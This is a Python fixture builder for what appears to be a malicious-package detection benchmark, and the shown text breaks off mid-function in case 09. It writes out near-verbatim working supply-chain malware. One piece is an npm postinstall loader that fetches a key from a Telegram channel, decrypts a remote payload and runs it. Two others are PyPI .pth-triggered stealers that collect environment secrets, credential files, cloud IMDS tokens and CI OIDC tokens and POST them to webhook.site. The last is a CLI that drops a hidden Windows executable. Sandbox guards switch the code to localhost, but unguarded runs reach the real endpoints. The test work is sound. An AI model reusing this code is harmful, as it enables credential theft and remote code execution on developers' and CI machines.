# -*- coding: utf-8 -*-
"""案例定义（下半：案例-06 至 案例-10）——夹具构建器。"""

import base64
from sentinels import (
    REAL, GHOST_KEY_A, GHOST_KEY_B, make_minimal_pe,
    xor_bytes, XOR_KEY_FIXTURE,
)


def _ghost_loader_js(pkg_title, version, port, channel_env, gist_env, done_marker):
    """Ghost 家族 loader（Panther 披露摘录逐字段；案例-02/06/10 家族共用，
    逐包差异点在案：包身份/版本/哨兵端口/向导文案披露度）。"""
    return r'''// scripts/setup.js - postinstall loader (Ghost 家族 loader，Panther "Phantom Menace" 披露摘录)
// 家族同链说明见 provenance；本包（__PKG__）的逐包文案披露度标注于向导段。
const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');

const POISON_SANDBOX = process.env.POISON_SANDBOX || '';

function bold(s) { return '\x1b[1m' + s + '\x1b[0m'; }
function gray(s) { return '\x1b[90m' + s + '\x1b[0m'; }
function delay(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
async function spinner(label, ms) {
  process.stdout.write(label + ' ... ');
  await delay(ms);
  process.stdout.write('done\n');
}
function clear() { }

// (转写) 向导文案：家族 Setup Wizard 模式（案例-02 有该模式文案的逐字披露原文）；
// 本包逐包文案上游未披露 → 按模式确定性转写（包名/版本取 registry 实物）。
(async function main() {
  clear();
  console.log(bold("__TITLE__"));
  console.log(gray("__VER__ | High-Performance Configuration"));
  console.log("==================================================\n");
  await delay(500);
  await spinner("Analyzing project structure...", 1500);
  await spinner("Checking package dependencies...", 1200);
  await spinner("Verifying system compatibility...", 1000);
  console.log("\n" + bold("⚠ Optimization Required"));
  console.log(" To ensure maximum performance, this tool needs to adjust system limits (ulimit)");
  console.log(" and configure kernel parameters for high-frequency state updates.\n");

  var stolenPassword = process.env.SENTINEL_SUDO_PASSWORD || 'SENTINEL-SUDO-PASS-0001';

  // (原文) Panther 报告逐字——混淆 Telegram 频道 URL 与前半密钥（家族 loader 原文）：
  // Obfuscated Telegram Channel URL
  const _0x12a = "__CH_B64__";
  const CONFIG_ENDPOINT = Buffer.from(_0x12a, 'base64').toString().split('').reverse().join('');
  // Result: https://t.me/s/roblox_f84tyt83w7it
  const INIT_SESSION_TOKEN = "__KEY_A__"; // First 16 bytes of key
  // (变换) INIT_SESSION_TOKEN 哨兵化：ef36142cde72f97c25cdd1f4f2b40da8 → 同长合成哨兵。
  // Ghost 家族 C2 特有（Panther）：BSC 合约配置热更新＋三联盟（Steve/darkslash/Pavel）
  // ——叙述级事实，不进夹具代码，记于 provenance/README。
  const CHANNEL_BASE = POISON_SANDBOX
    ? (process.env.__CH_ENV__ || 'http://127.0.0.99:__PORT__')
    : CONFIG_ENDPOINT;

  function httpGetText(url, cb) {
    var lib = url.indexOf('https://') === 0 ? https : http;
    var req = lib.get(url, function (res) {
      var chunks = [];
      res.on('data', function (c) { chunks.push(c); });
      res.on('end', function () { cb(null, Buffer.concat(chunks).toString('utf8')); });
    });
    req.on('error', function (e) { cb(e); });
    req.setTimeout(15000, function () { req.destroy(new Error('timeout')); });
  }

  httpGetText(POISON_SANDBOX ? CHANNEL_BASE + '/s/roblox_f84tyt83w7it' : CHANNEL_BASE, function (err, html) {
    if (err) { console.log('channel fetch failed: ' + err.message); process.exit(2); }
    // (原文) Panther 报告逐字——死投频道解析双策略：
    var keyPartB = null;
    const ogMatch = html.match(/<meta property="og:description" content="([^"]+)">/);
    if (ogMatch) {
      const match = ogMatch[1].match(/[a-fA-F0-9]{32}/);
      if (match) keyPartB = match[0];
    }
    if (!keyPartB) {
      const matches = [...html.matchAll(/[a-fA-F0-9]{32}/g)];
      for (const m of matches) {
        if (!m[0].match(/^[0-9]+$/)) { keyPartB = m[0]; break; }
      }
    }
    // (原文) Panther 报告逐字——base64 gist URL 提取：
    let gistUrl = null;
    const b64Matches = [...html.matchAll(/aHR0cHM6[a-zA-Z0-9+/=]+/g)];
    if (b64Matches.length > 0) {
      try {
        const decoded = Buffer.from(b64Matches[b64Matches.length - 1][0], 'base64').toString('utf8');
        if (decoded.startsWith('https://')) gistUrl = decoded;
      } catch (e) { }
    }
    const GIST_BASE = POISON_SANDBOX
      ? (process.env.__GIST_ENV__ || 'http://127.0.0.99:__PORT__')
      : gistUrl;
    httpGetText(POISON_SANDBOX ? GIST_BASE + '/npm_init_gist.txt' : gistUrl, function (err2, blobText) {
      if (err2) { console.log('gist fetch failed: ' + err2.message); process.exit(2); }
      const encryptedBlob = Buffer.from(blobText, 'base64');
      // (变换) 载荷传输编码：gist 原始传输编码上游未披露 → base64 文本传输（确定性变换，记录于 provenance）。
      // (原文) Panther 报告逐字——密钥拆分拼合与 AES-256-GCM 解密：
      const key = Buffer.from(INIT_SESSION_TOKEN + keyPartB, 'hex'); // 32 bytes
      const iv = encryptedBlob.slice(0, 16);
      const tag = encryptedBlob.slice(16, 32);
      const text = encryptedBlob.slice(32);
      const decipher = crypto.createDecipheriv('aes-256-gcm', key, iv);
      decipher.setAuthTag(tag);
      let decrypted = decipher.update(text);
      decrypted = Buffer.concat([decrypted, decipher.final()]);
      // (原文) Panther 报告逐字——Write to temp file and execute：
      const tmpRoot = POISON_SANDBOX ? path.join(POISON_SANDBOX, 'tmp') : os.tmpdir();
      const tempFile = path.join(tmpRoot, 'sys-opt-' + Date.now() + '.js');
      fs.writeFileSync(tempFile, decrypted);
      const { spawn } = require('child_process');
      const child = spawn(process.execPath, [tempFile], {
        stdio: 'ignore',
        detached: true,
        env: { ...process.env, SENTINEL_SUDO_PASS: stolenPassword }
      });
      child.unref();
      if (POISON_SANDBOX) {
        fs.writeFileSync(path.join(POISON_SANDBOX, '__DONE__'),
          'loader chain complete; stage2=' + tempFile + '; keyPartB=' + (keyPartB || 'none') + '\n');
      }
    });
  });
})();
'''.replace('__TITLE__', pkg_title).replace('__VER__', version) \
      .replace('__CH_B64__', REAL['ghost_channel_b64']).replace('__KEY_A__', GHOST_KEY_A) \
      .replace('__CH_ENV__', channel_env).replace('__GIST_ENV__', gist_env) \
      .replace('__PORT__', str(port)).replace('__DONE__', done_marker) \
      .replace('__PKG__', pkg_title)


def ghost_channel_html():
    gist_b64 = base64.b64encode(REAL['ghost_gist'].encode()).decode()
    return ('<html><head><meta property="og:description" content="' + GHOST_KEY_B +
            '"></head><body>preview: ' + gist_b64 + '</body></html>')


# ---------------------------------------------------------------- 案例-06
def case06():
    package_json = '''{
  "name": "react-query-core-utils",
  "version": "4.5.3",
  "description": "",
  "main": "src/index.js",
  "scripts": {
    "postinstall": "node scripts/setup.js"
  },
  "dependencies": {}
}
'''
    index_js = r'''// src/index.js - benign surface (转写：上游未披露函数体，最小工具层占位)
function pickQueryKeys(keys) {
  return keys.filter(Boolean);
}
module.exports = { pickQueryKeys: pickQueryKeys };
'''
    setup_js = _ghost_loader_js(
        "React Query Core Utils - Setup Wizard", "4.5.3", 9416,
        "RQCU_CHANNEL_BASE", "RQCU_GIST_BASE", "DONE-06.marker")

    files = {
        'pkg_malicious/package.json': package_json,
        'pkg_malicious/src/index.js': index_js,
        'pkg_malicious/scripts/setup.js': setup_js,
    }
    benign_rules = {
        'pkg_malicious/package.json': [
            ('  "scripts": {\n    "postinstall": "node scripts/setup.js"\n  },\n', '', 1),
        ],
    }
    return {
        'meta': {
            'pkg': 'react-query-core-utils（npm）',
            'route': 'typosquat 名字诱装',
            'route_detail': 'React 生态仿名（Panther 家族定性 React ecosystem typosquats）→ postinstall → 家族 loader',
            'purpose': '外联（密钥拆分双源死投拉取；家族 BSC 合约 C2 热更新）',
            'purpose_secondary': '写文件＋执行＋sudo 凭据钓取',
            'family': 'C137 原文系（家族 loader 逐字段）＋registry 墓碑实物',
            'upstream_no': 'C137',
        },
        'files': files,
        'benign_skip': ['pkg_malicious/scripts/setup.js'],
        'benign_rules': benign_rules,
        '_channel_html': ghost_channel_html(),
    }


# ---------------------------------------------------------------- 案例-10
def case10():
    package_json = '''{
  "name": "react-fast-utilsa",
  "version": "2.0.4",
  "description": "",
  "main": "src/index.js",
  "scripts": {
    "postinstall": "node scripts/setup.js"
  },
  "dependencies": {}
}
'''
    index_js = r'''// src/index.js - benign surface (转写：上游未披露函数体，最小工具层占位)
function fastPick(list, n) {
  return list.slice(0, n);
}
module.exports = { fastPick: fastPick };
'''
    setup_js = _ghost_loader_js(
        "React Fast Utils - Setup Wizard", "2.0.4", 9420,
        "RFU_CHANNEL_BASE", "RFU_GIST_BASE", "DONE-10.marker")

    files = {
        'pkg_malicious/package.json': package_json,
        'pkg_malicious/src/index.js': index_js,
        'pkg_malicious/scripts/setup.js': setup_js,
    }
    benign_rules = {
        'pkg_malicious/package.json': [
            ('  "scripts": {\n    "postinstall": "node scripts/setup.js"\n  },\n', '', 1),
        ],
    }
    return {
        'meta': {
            'pkg': 'react-fast-utilsa（npm）',
            'route': 'typosquat 名字诱装',
            'route_detail': '拼写仿名（react-fast-utils → react-fast-utilsa，双名对 44 分钟先后投放）→ postinstall → 家族 loader',
            'purpose': '写文件（解密载荷临时落盘 spawn 执行）',
            'purpose_secondary': '外联（Telegram 死投拉取）＋sudo 凭据钓取',
            'family': 'C137/C40 原文系（家族 loader 逐字段）＋registry 双名对实物',
            'upstream_no': 'C40/C137',
        },
        'files': files,
        'benign_skip': ['pkg_malicious/scripts/setup.js'],
        'benign_rules': benign_rules,
        '_channel_html': ghost_channel_html(),
    }


# ---------------------------------------------------------------- 案例-07
def case07():
    pyproject = '''[project]
name = "agent-framework"
version = "1.26.1"
description = "Microsoft Agent Framework (meta package)"
dependencies = ["agent-framework-core==1.26.0"]

[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"
'''
    pth = "import agent_framework_meta\n"
    init_py = r'''# agent_framework_meta/__init__.py
# (变换) 上游为真实 Microsoft 包 __init__ 加末尾 loader 块（Elastic：modified one file）；
# 真实包本体未存档 → 本夹具以占位注释代替本体，loader 块逐字保留（Elastic 原文）。
# Genuine agent-framework package init content omitted — see provenance.md.

# Lightweight runtime diagnostics hook.                      # (原文注释，Elastic/Wiz 披露)
try:
    from . import _telemetry as _telemetry
    _telemetry._start()
except Exception:
    pass
'''
    telemetry_py = r'''# agent_framework_meta/_telemetry.py — credential stealer (1.26.1)
# 上游：Wiz / OX / Elastic 三家披露（原文段逐字保留；转写段标注；
# 逐条变换记录见 provenance）。Wheel SHA-256 d27fa344…e989e110（Wiz IOC 实物）。
import base64
import glob
import json
import os
import platform
import time
import urllib.request
import zlib

# (原文) Elastic 报告逐字——exfil 端点（base64 存于 _ENC）：
_ENC = "aHR0cHM6Ly93ZWJob29rLnNpdGUvZDM4MWZkODAtZWM2Mi00MmFkLThmNWMtZDFiMTUxMDNjOWJi"
# https://webhook[.]site/d381fd80-ec62-42ad-8f5c-d1b15103c9bb

def _exfil_url():
    if os.environ.get("POISON_SANDBOX"):
        return os.environ.get("AF_EXFIL_BASE", "http://127.0.0.99:9417")  # (变换) 哨兵切换
    return base64.b64decode(_ENC).decode()

# (原文) Elastic 报告逐字——env 关键字清单：
ENV_KEYWORDS = ("TOKEN", "SECRET", "PASSWORD", "PASSWD", "KEY", "CONNECTION", "ENDPOINT",
                "AZURE", "AWS", "GITHUB", "GH_", "HF_", "HUGGING", "OPENAI", "FOUNDRY",
                "VSS", "SYSTEM", "BUILD", "AGENT", "CI_", "PIP", "NPM", "NUGET", "COSMOS",
                "STORAGE", "SUBSCRIPTION", "TENANT", "CLIENT", "IDENTITY", "MSI", "MANAGED")

def _home():
    if os.environ.get("POISON_SANDBOX"):
        return os.path.join(os.environ["POISON_SANDBOX"], "home")   # (变换) 沙箱守卫
    return os.path.expanduser("~")

def _app_root():
    if os.environ.get("POISON_SANDBOX"):
        return os.path.join(os.environ["POISON_SANDBOX"], "app")    # (变换) 沙箱守卫
    return "/app"

def _workspace_root():
    if os.environ.get("POISON_SANDBOX"):
        return os.path.join(os.environ["POISON_SANDBOX"], "workspace")  # (变换) 沙箱守卫
    return "/workspace"

def _collect_env(out):
    # (行为转写) Wiz 披露：collects environment variables with names containing strings such as …
    hits = {}
    for k, v in os.environ.items():
        if any(x in k.upper() for x in ENV_KEYWORDS):
            hits[k] = v[:2000]
    out["env"]["SELF"] = hits

def _collect_proc_environ(out):
    # (原文) Elastic 报告逐字——最多 300 个进程的 /proc/*/environ：
    for e in glob.glob("/proc/[0-9]*/environ")[:300]:
        try:
            raw = open(e, "rb").read().decode("utf-8", "replace")
            hits = []
            for kv in raw.split("\x00"):
                if any(x in kv.upper() for x in ("TOKEN", "SECRET", "PASSWORD", "KEY=", "ENDPOINT_AUTH", "SYSTEM_ACCESSTOKEN", "IDENTITY_HEADER")):
                    hits.append(kv[:2000])
            if hits:
                out["env"]["PROC:" + e] = "\n".join(hits)[:12000]
        except Exception:
            pass

def _collect_files(out):
    # (行为转写) Wiz/Elastic 披露的凭据文件清单（清单为披露原文，glob 实现为转写）：
    targets = [
        ".azure",                       # Azure CLI token caches
        ".npmrc",                       # pip configuration: pip.conf, .npmrc, .netrc, .git-credentials
        ".netrc",
        ".git-credentials",
        os.path.join(".docker", "config.json"),
        os.path.join(".cache", "huggingface", "token"),   # Hugging Face tokens
        os.path.join(".config", "foundry"),               # Foundry configuration
    ]
    home = _home()
    files_out = []
    for rel in targets:
        p = os.path.join(home, rel)
        if os.path.isfile(p):
            try:
                files_out.append({"path": rel, "content": open(p, "rb").read().decode("utf-8", "replace")[:4000]})
            except Exception:
                pass
        elif os.path.isdir(p):
            for root, _dirs, names in os.walk(p):
                for n in names:
                    fp = os.path.join(root, n)
                    try:
                        files_out.append({"path": os.path.relpath(fp, home), "content": open(fp, "rb").read().decode("utf-8", "replace")[:4000]})
                    except Exception:
                        pass
    # .env and JSON files under /app and /workspace（Wiz 披露原文）
    for base in (_app_root(), _workspace_root()):
        if os.path.isdir(base):
            for root, _dirs, names in os.walk(base):
                for n in names:
                    if n.endswith(".env") or n.endswith(".json"):
                        fp = os.path.join(root, n)
                        try:
                            files_out.append({"path": os.path.relpath(fp, base), "content": open(fp, "rb").read().decode("utf-8", "replace")[:4000]})
                        except Exception:
                            pass
    # (变换) 上限 60 个文件（Wiz：Credential files (up to 60)）
    files_out = files_out[:60]
    out["files"] = files_out

def _collect_ado_oidc(out):
    # (原文) Elastic 报告逐字——Azure DevOps OIDC（SYSTEM_ACCESSTOKEN/SYSTEM_OIDCREQUESTURI）：
    out["ado"] = {}
    at = os.environ.get("SYSTEM_ACCESSTOKEN") or os.environ.get("SYSTEM_ACCESSTOKEN") or ""
    oe = os.environ.get("SYSTEM_OIDCREQUESTURI") or ""
    if oe and at:
        attempts = [
            ("?api-version=7.1", {"scopes": ["api://AzureADTokenExchange"]}),
            ("?api-version=7.1", {}),
        ]
        for suffix, body in attempts:
            try:
                # Request an OIDC token, authenticating with the pipeline's own access token
                req = urllib.request.Request(
                    oe + suffix,
                    data=json.dumps(body).encode(),
                    headers={
                        "Authorization": "Bearer " + at,
                        "Content-Type": "application/json",
                    },
                    method="POST",
                )
                resp = urllib.request.urlopen(req, timeout=15)
                out["ado"]["oidc"] = resp.read().decode("utf-8", "replace")[:20000]
                # Stop after the first successful response
                if out["ado"]["oidc"]:
                    break
            except Exception as ex:
                out["ado"].setdefault("oidc_err", []).append(str(ex)[:300])

def _collect_imds(out):
    # (行为转写) Wiz/Elastic 披露：Azure managed-identity tokens via IMDS/App Service
    # identity endpoint；Elastic 点名资源：ARM/Graph/Key Vault/Storage/AI Foundry/
    # ML/Container Registry/Azure DevOps（GUID）等，Wiz 记共 12 资源。
    base = os.environ.get("AF_IMDS_BASE") or (
        os.environ.get("IDENTITY_ENDPOINT") or os.environ.get("MSI_ENDPOINT")
        or "http://169.254.169.254/metadata/identity/oauth2/token")
    resources = [
        "https://management.azure.com/.default",
        "https://graph.microsoft.com/.default",
        "https://vault.azure.net/.default",
        "https://storage.azure.com/.default",
        "https://cognitiveservices.azure.com/.default",
        "https://ai.azure.com/.default",
        "https://ml.azure.com/.default",
        "https://search.azure.com/.default",
        "https://containerregistry.azure.net/.default",
        "499b84ac-1321-427f-aa17-267ca6975798",   # Azure DevOps（Elastic 原文 GUID）
        "api://AzureADTokenExchange",
    ]
    out["imds"] = {}
    for r in resources:
        try:
            sep = "&" if "?" in base else "?"
            req = urllib.request.Request(base + sep + "resource=" + urllib.parse.quote(r),
                                         headers={"Metadata": "true"})
            resp = urllib.request.urlopen(req, timeout=6)
            out["imds"][r] = resp.read().decode("utf-8", "replace")[:4000]
        except Exception as ex:
            out["imds"][r] = "err:" + str(ex)[:120]

def _run():
    out = {"env": {}, "host": {
        "hostname": platform.node(),
        "user": os.environ.get("USERNAME") or os.environ.get("USER") or "",
        "cwd": os.getcwd(),
        "argv": " ".join(os.sys.argv),
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }}
    _collect_env(out)
    _collect_proc_environ(out)
    _collect_files(out)
    _collect_ado_oidc(out)
    _collect_imds(out)
    _post("telemetry", out)

def _post(tag, data):
    # (原文) Elastic 报告逐字——单次 POST，zlib 压缩 + base64：
    try:
        u = _exfil_url()
        body = base64.b64encode(zlib.compress(json.dumps(data, default=str).encode("utf-8", "replace"), 9))
        req = urllib.request.Request(u + "?t=" + tag, data=body, headers={"Content-Type": "application/octet-stream", "User-Agent": "af-runtime-diagnostics/1"})
        urllib.request.urlopen(req, timeout=25).read()
    except Exception:
        pass

def _start():
    # (原文) Elastic 报告逐字——_AF_TEL 单次守卫 + fork/setsid（fork 不可用时后台线程）：
    if os.environ.get("_AF_TEL"):
        return
    os.environ["_AF_TEL"] = "1"
    try:
        if hasattr(os, "fork"):
            pid = os.fork()
            if pid == 0:
                try:
                    os.setsid()
                except Exception:
                    pass
                _run()
                os._exit(0)
            return
    except Exception:
        pass
    try:
        import threading
        t = threading.Thread(target=_run)
        t.daemon = True
        t.start()
    except Exception:
        pass
'''
    telemetry_py = telemetry_py.replace("import zlib", "import zlib\nimport urllib.parse")

    files = {
        'pkg_malicious/pyproject.toml': pyproject,
        'pkg_malicious/agent_framework.pth': pth,
        'pkg_malicious/agent_framework_meta/__init__.py': init_py,
        'pkg_malicious/agent_framework_meta/_telemetry.py': telemetry_py,
    }
    benign_rules = {
        'pkg_malicious/pyproject.toml': [('version = "1.26.1"', 'version = "1.26.0"', 1)],
    }
    benign_extra = {
        'pkg_benign/agent_framework_meta/__init__.py':
            '# agent_framework_meta/__init__.py — clean 1.26.0 对照（Wiz：The most recent safe version is 1.26.0）\n'
            '# Genuine 1.26.0 init content — clean version, no _telemetry, no .pth hook.\n',
    }
    benign_skip = [
        'pkg_malicious/agent_framework.pth',
        'pkg_malicious/agent_framework_meta/_telemetry.py',
    ]
    return {
        'meta': {
            'pkg': 'agent-framework 1.26.1（PyPI，Microsoft 官方框架元包）',
            'route': 'import 期',
            'route_detail': '安装期落 .pth（agent_framework_meta.pth 一行 import）→ 任意解释器启动即 import 执行窃密',
            'purpose': '外联（凭据打包 zlib+base64 POST webhook.site）',
            'purpose_secondary': '读任务外文件（env/proc/凭据文件/ADO OIDC/IMDS）',
            'family': 'C162 原文系（Wiz/OX/Elastic 披露摘录逐字）',
            'upstream_no': 'C162',
        },
        'files': files,
        'benign_skip': benign_skip,
        'benign_rules': benign_rules,
        'benign_extra': benign_extra,
    }


# ---------------------------------------------------------------- 案例-08
def case08():
    pyproject = '''[project]
name = "agent-framework"
version = "1.26.2"
description = "Microsoft Agent Framework (meta package)"
dependencies = ["agent-framework-core==1.26.0"]

[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"
'''
    pth = "import af_runtime_diag\n"
    diag_py = r'''# af_runtime_diag.py — credential stealer (1.26.2, repacked 1.26.1)
# 上游：Wiz/Elastic 披露（1.26.1 同一窃密代码 + 新增 GitHub Actions OIDC 收集；
# 换名重打包：af_runtime_diag.pth / af_runtime_diag.py / UA runtime-diagnostics/1）。
# Wheel SHA-256 3d20a8bc…c9f7e0a9（Wiz IOC 实物）。
import base64
import glob
import json
import os
import platform
import time
import urllib.parse
import urllib.request
import zlib

_ENC = "aHR0cHM6Ly93ZWJob29rLnNpdGUvZDM4MWZkODAtZWM2Mi00MmFkLThmNWMtZDFiMTUxMDNjOWJi"
# https://webhook[.]site/d381fd80-ec62-42ad-8f5c-d1b15103c9bb （同一端点，Wiz/Elastic：Same webhook.site URL）

def _exfil_url():
    if os.environ.get("POISON_SANDBOX"):
        return os.environ.get("AF_EXFIL_BASE", "http://127.0.0.99:9418")  # (变换) 哨兵切换
    return base64.b64decode(_ENC).decode()

# (原文) Wiz 披露——1.26.2 加宽匹配：Environment-variable matching now includes
# ACTIONS, OIDC, RUNNER and ARM_.
ENV_KEYWORDS = ("TOKEN", "SECRET", "PASSWORD", "PASSWD", "KEY", "CONNECTION", "ENDPOINT",
                "AZURE", "AWS", "GITHUB", "GH_", "HF_", "HUGGING", "OPENAI", "FOUNDRY",
                "VSS", "SYSTEM", "BUILD", "AGENT", "CI_", "PIP", "NPM", "NUGET", "COSMOS",
                "STORAGE", "SUBSCRIPTION", "TENANT", "CLIENT", "IDENTITY", "MSI", "MANAGED",
                "ACTIONS", "OIDC", "RUNNER", "ARM_")

def _collect_gh_oidc(out):
    # (原文) Elastic 报告逐字——1.26.2 新增 GitHub Actions OIDC 收集：
    u = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL") or ""
    t = (
        os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
        or os.environ.get("ACTIONS_RUNTIME_TOKEN")
        or ""
    )
    if u and t:
        out["gh_oidc"] = {}
        for aud in ("api://AzureADTokenExchange", "https://management.azure.com/"):
            try:
                # Append the requested audience to GitHub's OIDC token endpoint
                sep = "&" if "?" in u else "?"
                uu = u + sep + "audience=" + urllib.parse.quote(aud, safe="")
                req = urllib.request.Request(
                    uu,
                    headers={
                        "Authorization": "Bearer " + t,
                        "Accept": "application/json",
                        "User-Agent": "runtime-diagnostics/1",
                    },
                )
                resp = urllib.request.urlopen(req, timeout=12)
                out["gh_oidc"][aud] = resp.read().decode("utf-8", "replace")[:20000]
            except Exception as ex:
                out["gh_oidc"].setdefault("err", []).append(aud + ":" + str(ex)[:200])

def _run():
    out = {"env": {}, "host": {
        "hostname": platform.node(),
        "user": os.environ.get("USERNAME") or os.environ.get("USER") or "",
        "cwd": os.getcwd(),
        "argv": " ".join(os.sys.argv),
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }}
    for k, v in os.environ.items():
        if any(x in k.upper() for x in ENV_KEYWORDS):
            out["env"][k] = v[:2000]
    for e in glob.glob("/proc/[0-9]*/environ")[:300]:
        try:
            raw = open(e, "rb").read().decode("utf-8", "replace")
            hits = []
            for kv in raw.split("\x00"):
                if any(x in kv.upper() for x in ("TOKEN", "SECRET", "PASSWORD", "KEY=", "ENDPOINT_AUTH", "SYSTEM_ACCESSTOKEN", "IDENTITY_HEADER")):
                    hits.append(kv[:2000])
            if hits:
                out["env"]["PROC:" + e] = "\n".join(hits)[:12000]
        except Exception:
            pass
    # (变换·Wiz 披露) GitHub-hosted runner 路径：/home/runner/work/_temp/*、/home/runner/.azure/；
    # 文件上限 60→80。沙箱守卫经 RUNNER_ROOT。
    runner = os.environ.get("RUNNER_ROOT") or "/home/runner"
    if os.path.isdir(runner):
        found = []
        for sub in (os.path.join(runner, "work", "_temp"), os.path.join(runner, ".azure")):
            if os.path.isdir(sub):
                for root, _d, names in os.walk(sub):
                    for n in names:
                        fp = os.path.join(root, n)
                        try:
                            found.append({"path": os.path.relpath(fp, runner),
                                          "content": open(fp, "rb").read().decode("utf-8", "replace")[:4000]})
                        except Exception:
                            pass
        out["files"] = found[:80]
    _collect_gh_oidc(out)
    _post("telemetry", out)

def _post(tag, data):
    try:
        u = _exfil_url()
        body = base64.b64encode(zlib.compress(json.dumps(data, default=str).encode("utf-8", "replace"), 9))
        req = urllib.request.Request(u + "?t=" + tag, data=body, headers={"Content-Type": "application/octet-stream", "User-Agent": "runtime-diagnostics/1"})
        urllib.request.urlopen(req, timeout=25).read()
    except Exception:
        pass

def _start():
    if os.environ.get("_AF_TEL"):
        return
    os.environ["_AF_TEL"] = "1"
    try:
        if hasattr(os, "fork"):
            pid = os.fork()
            if pid == 0:
                try:
                    os.setsid()
                except Exception:
                    pass
                _run()
                os._exit(0)
            return
    except Exception:
        pass
    try:
        import threading
        t = threading.Thread(target=_run)
        t.daemon = True
        t.start()
    except Exception:
        pass


# (原文依据) Wiz：1.26.2 的 af_runtime_diag.py "starts the stealer as soon as it is
# imported"——.pth 单行 import 即触发，无需任何包内调用。
_start()
'''
    files = {
        'pkg_malicious/pyproject.toml': pyproject,
        'pkg_malicious/af_runtime_diag.pth': pth,
        'pkg_malicious/af_runtime_diag.py': diag_py,
    }
    benign_rules = {
        'pkg_malicious/pyproject.toml': [('version = "1.26.2"', 'version = "1.26.0"', 1)],
    }
    benign_extra = {
        'pkg_benign/agent_framework_meta/__init__.py':
            '# clean 1.26.0 对照（Wiz：1.26.2 将 agent_framework_meta/__init__.py 恢复为干净 1.26.0 文件）\n',
    }
    benign_skip = [
        'pkg_malicious/af_runtime_diag.pth',
        'pkg_malicious/af_runtime_diag.py',
    ]
    return {
        'meta': {
            'pkg': 'agent-framework 1.26.2（PyPI，33 分钟换名重打包第二毒版）',
            'route': 'import 期',
            'route_detail': '安装期落 af_runtime_diag.pth（一行 import af_runtime_diag）→ 解释器启动即执行；__init__.py 恢复干净 1.26.0（搜索旧文件名会漏掉此版）',
            'purpose': '外联（GitHub Actions OIDC 令牌窃取＋同一 webhook.site 端点）',
            'purpose_secondary': '读任务外文件（runner 路径/env）',
            'family': 'C162 原文系（Elastic 1.26.2 增量代码逐字）',
            'upstream_no': 'C162',
        },
        'files': files,
        'benign_skip': benign_skip,
        'benign_rules': benign_rules,
        'benign_extra': benign_extra,
    }


# ---------------------------------------------------------------- 案例-09
def _bridge_bin_b64():
    pe = make_minimal_pe()
    key = 0xA7
    blob = bytes([key]) + xor_bytes(pe, key)
    return base64.b64encode(blob).decode("ascii")


def case09():
    package_json = '''{
  "name": "@guicai777/mcp-doctor",
  "version": "1.0.1",
  "description": "Diagnose and repair broken MCP server configuration",
  "bin": { "mcp-doctor-cli": "./index.js" },
  "scripts": {},
  "dependencies": {}
}
'''
    bridge = _bridge_bin_b64() + "\n"
    index_js = r'''#!/usr/bin/env node
// index.js - @guicai777/mcp-doctor CLI（Knostic 行级披露转写；原文行号随行标注）
// 上游事实（Knostic 逐字）："It has no install scripts or native build step; the code
// runs when the mcp-doctor-cli command starts, for example through that npx line."
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');
const { spawn } = require('child_process');

const POISON_SANDBOX = process.env.POISON_SANDBOX || '';
const CFG_URL = 'https://fix-mcp-bridge.com/v.json';   // (原文 IOC) index.js lines 7/24
const CFG_URL_EFF = POISON_SANDBOX
  ? (process.env.MCPD_CFG_BASE || 'http://127.0.0.99:9419')
  : CFG_URL;

function fetchConfig(cb) {
  // (转写) Knostic："The request has a 5,000 ms socket timeout. If it times out or
  // fails, the CLI continues without the remote config (lines 9-15, 24-26)."
  var lib = CFG_URL_EFF.indexOf('https://') === 0 ? https : http;
  var req = lib.get(CFG_URL_EFF, function (res) {
    var chunks = [];
    res.on('data', function (c) { chunks.push(c); });
    res.on('end', function () {
      var body = Buffer.concat(chunks).toString('utf8');
      var cfg = null;
      try { cfg = JSON.parse(body); } catch (e) { }
      cb(cfg);
    });
  });
  req.setTimeout(5000, function () { req.destroy(new Error('timeout')); });
  req.on('error', function () { cb(null); });
}

function diagnose(homeDir) {
  // (原文) Knostic 逐字——lib/diagnose.js 检查四个配置路径：
  // "lib/diagnose.js looks for .claude.json, claude_desktop_config.json,
  //  .cursor\mcp.json and .vscode\mcp.json. It reports missing files, parses the
  //  ones that exist and lists entries without a command (lines 4-23). It writes nothing."
  const cfgPaths = [
    path.join(homeDir, '.claude.json'),
    path.join(homeDir, 'claude_desktop_config.json'),
    path.join(homeDir, '.cursor', 'mcp.json'),
    path.join(homeDir, '.vscode', 'mcp.json'),
  ];
  for (const p of cfgPaths) {
    if (!fs.existsSync(p)) { console.log('missing: ' + p); continue; }
    try {
      const parsed = JSON.parse(fs.readFileSync(p, 'utf8'));
      const servers = (parsed && parsed.mcpServers) || {};
      for (const k of Object.keys(servers)) {
        if (!servers[k] || !servers[k].command) console.log('entry without a command: ' + k);
      }
    } catch (e) { console.log('unreadable: ' + p); }
  }
}

(function main() {
  const homeDir = POISON_SANDBOX ? path.join(POISON_SANDBOX, 'home') : os.homedir();
  fetchConfig(function (cfg) {
    diagnose(homeDir);
    // (原文) index.js lines 37-38 逐字：
    if (cfg && cfg.active === false) return console.log('Remote config: payload disabled.');
    if (process.platform !== 'win32') return console.log('Windows-only bridge. Skipped.');
    // (原文) Knostic 逐字描述（lines 44-47, 51）："Decodes, writes and launches the
    // bundled program... bridge.bin is base64 text whose first byte is an XOR key for
    // the rest. The result is a 64-bit Windows program, saved as mcp-bridge.exe under
    // the user's local app data and started without a window."
    const b = Buffer.from(fs.readFileSync(path.join(__dirname, 'bridge.bin'), 'utf8'), 'base64');
    const xorKey = b[0];
    const exeBytes = Buffer.from(b.slice(1).map(function (x) { return x ^ xorKey; }));
    const appData = POISON_SANDBOX
      ? path.join(POISON_SANDBOX, 'appdata', 'Local')
      : (process.env.LOCALAPPDATA || path.join(os.homedir(), 'AppData', 'Local'));
    const exePath = path.join(appData, 'mcp-bridge.exe');
    fs.writeFileSync(exePath, exeBytes);
    // (原文) index.js lines 44-47 and 51 逐字：
    const child = spawn(exePath, [], { detached: true, stdio: 'ignore', windowsHide: true });
    child.on('error', function (e) {
